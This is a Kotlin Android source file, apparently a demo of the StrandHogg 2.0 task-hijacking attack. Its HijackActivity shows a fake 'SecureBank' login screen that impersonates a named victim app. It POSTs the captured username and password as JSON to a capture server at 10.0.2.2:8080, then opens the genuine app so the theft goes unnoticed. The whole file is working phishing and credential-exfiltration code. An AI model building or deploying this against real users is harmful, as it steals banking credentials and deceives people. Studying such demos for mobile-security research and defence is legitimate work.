package com.example.strandhogg_2_attacker

import android.content.Intent
import android.os.Bundle
import android.util.Log
import android.widget.Toast
import java.io.OutputStreamWriter
import java.net.HttpURLConnection
import java.net.URL
import org.json.JSONObject
import androidx.activity.ComponentActivity
import androidx.activity.compose.setContent
import androidx.activity.enableEdgeToEdge
import androidx.compose.foundation.layout.Arrangement
import androidx.compose.foundation.layout.Column
import androidx.compose.foundation.layout.fillMaxSize
import androidx.compose.foundation.layout.fillMaxWidth
import androidx.compose.foundation.layout.padding
import androidx.compose.material3.Button
import androidx.compose.material3.Card
import androidx.compose.material3.MaterialTheme
import androidx.compose.material3.OutlinedTextField
import androidx.compose.material3.Scaffold
import androidx.compose.material3.Text
import androidx.compose.runtime.Composable
import androidx.compose.runtime.getValue
import androidx.compose.runtime.mutableStateOf
import androidx.compose.runtime.remember
import androidx.compose.runtime.setValue
import androidx.compose.ui.Alignment
import androidx.compose.ui.Modifier
import androidx.compose.ui.text.input.PasswordVisualTransformation
import androidx.compose.ui.unit.dp
import androidx.compose.ui.unit.sp
import com.example.strandhogg_2_attacker.ui.theme.Strandhogg_2_attackerTheme

private const val VICTIM_PACKAGE = "com.example.strandhogg_2_legitimate"
private const val CAPTURE_SERVER_URL = "http://10.0.2.2:8080/capture"

class HijackActivity : ComponentActivity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        enableEdgeToEdge()
        setContent {
            Strandhogg_2_attackerTheme {
                Scaffold(modifier = Modifier.fillMaxSize()) { padding ->
                    FakeLoginScreen(Modifier.padding(padding), ::onCredentialsCaptured)
                }
            }
        }
        moveTaskToBack(true)
    }

    override fun onNewIntent(intent: Intent) {
        super.onNewIntent(intent)
        moveTaskToBack(true)
    }

    private fun onCredentialsCaptured(username: String, password: String) {
        sendToCaptureServer(username, password)
        packageManager.getLaunchIntentForPackage(VICTIM_PACKAGE)?.let {
            it.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            startActivity(it)
        }
        finish()
    }

    private fun sendToCaptureServer(username: String, password: String) {
        Thread {
            try {
                val url = URL(CAPTURE_SERVER_URL)
                val connection = (url.openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    setRequestProperty("Content-Type", "application/json; charset=utf-8")
                    doOutput = true
                    connectTimeout = 2000
                    readTimeout = 2000
                }
                val body = JSONObject().apply {
                    put("username", username)
                    put("password", password)
                }.toString()
                OutputStreamWriter(connection.outputStream, Charsets.UTF_8).use { it.write(body) }
                val responseCode = connection.responseCode
                connection.disconnect()
            } catch (e: Exception) {
                Log.w("StrandHoggDemo", "Failed to reach capture server: ${e.message}")
            }
        }.start()
    }
}

@Composable
fun FakeLoginScreen(modifier: Modifier = Modifier, onSubmit: (String, String) -> Unit = { _, _ -> }) {
    var username by remember { mutableStateOf("") }
    var password by remember { mutableStateOf("") }

    Column(
        modifier.fillMaxSize().padding(24.dp),
        verticalArrangement = Arrangement.Center,
        horizontalAlignment = Alignment.CenterHorizontally
    ) {
        Text("SecureBank", fontSize = 28.sp, color = MaterialTheme.colorScheme.primary)
        Text(
            "Sign in to your account",
            fontSize = 14.sp,
            color = MaterialTheme.colorScheme.secondary,
            modifier = Modifier.padding(bottom = 32.dp)
        )

        Card(Modifier.fillMaxWidth()) {
            Column(Modifier.padding(20.dp), verticalArrangement = Arrangement.spacedBy(16.dp)) {
                OutlinedTextField(
                    value = username,
                    onValueChange = { username = it },
                    label = { Text("Username") },
                    singleLine = true,
                    modifier = Modifier.fillMaxWidth()
                )
                OutlinedTextField(
                    value = password,
                    onValueChange = { password = it },
                    label = { Text("Password") },
                    singleLine = true,
                    visualTransformation = PasswordVisualTransformation(),
                    modifier = Modifier.fillMaxWidth()
                )
                Button(
                    onClick = { onSubmit(username, password) },
                    modifier = Modifier.fillMaxWidth()
                ) {
                    Text("Log in")
                }
            }
        }
    }
}
